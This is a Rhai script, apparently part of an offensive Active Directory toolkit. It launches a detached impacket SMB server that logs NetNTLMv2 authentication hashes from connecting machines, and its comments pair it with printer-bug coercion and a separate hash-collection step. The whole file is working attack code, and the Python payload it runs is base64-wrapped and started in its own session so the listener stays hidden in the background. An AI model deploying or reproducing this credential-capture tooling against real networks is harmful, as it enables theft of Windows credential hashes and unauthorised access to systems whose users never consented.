// capture_smb_start.rhai - start a detached SMB capture listener.
// args: panel listen_ip port
// Authentications against the listener are logged (NetNTLMv2 recoverable
// from the log). Trigger with coerce_printerbug or wait for inbound auth.
// Returns listener id; use capture_read to collect hashes.

let venv = "./data/ad_bridge";
let lip = args[1];
let lport = args[2];
if lip == "" || lport == "" {
    return "ERROR usage: capture_smb_start panel listen_ip port";
}
let b64_venv = internal_base64_encode(venv);
let b64_lip = internal_base64_encode(lip);
let b64_lport = internal_base64_encode(lport);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import sys, os, glob, subprocess, time\nvenv, lip, lport = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_lip + "\")" + ", " + "_b64d(\"" + b64_lport + "\")" + "\nex = glob.glob(os.path.join(venv, 'bin', 'smbserver.py'))\nif not ex:\n    print('CAPTURE_ERR smbserver.py not found - run ad_bridge_setup'); sys.exit(0)\nlid = 'cap%s' % int(time.time())\nlogf = os.path.join(venv, lid + '.log')\npidf = os.path.join(venv, lid + '.pid')\npy = r\"\"\"\nimport sys, os, logging, traceback\nlogf = sys.argv[4]\nlogging.basicConfig(filename=logf, level=logging.INFO)\ntry:\n    from impacket.smbserver import SimpleSMBServer\n    srv = SimpleSMBServer(sys.argv[2], int(sys.argv[3]))\n    srv.addShare('share', '/tmp', 'cap')\n    srv.setSMB2Support(True)\n    srv.start()\nexcept Exception:\n    open(logf, 'a').write('\\n' + traceback.format_exc())\n\"\"\"\np = subprocess.Popen([os.path.join(venv, 'bin', 'python'), '-c', py,\n                      os.path.join(venv, 'lib'), lip, lport, logf],\n                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,\n                     start_new_session=True)\nopen(pidf, 'w').write(str(p.pid))\nprint('CAPTURE_OK id=' + lid + ' pid=' + str(p.pid) + ' log=' + logf)\n";
return internal_python_in_venv(venv, code);
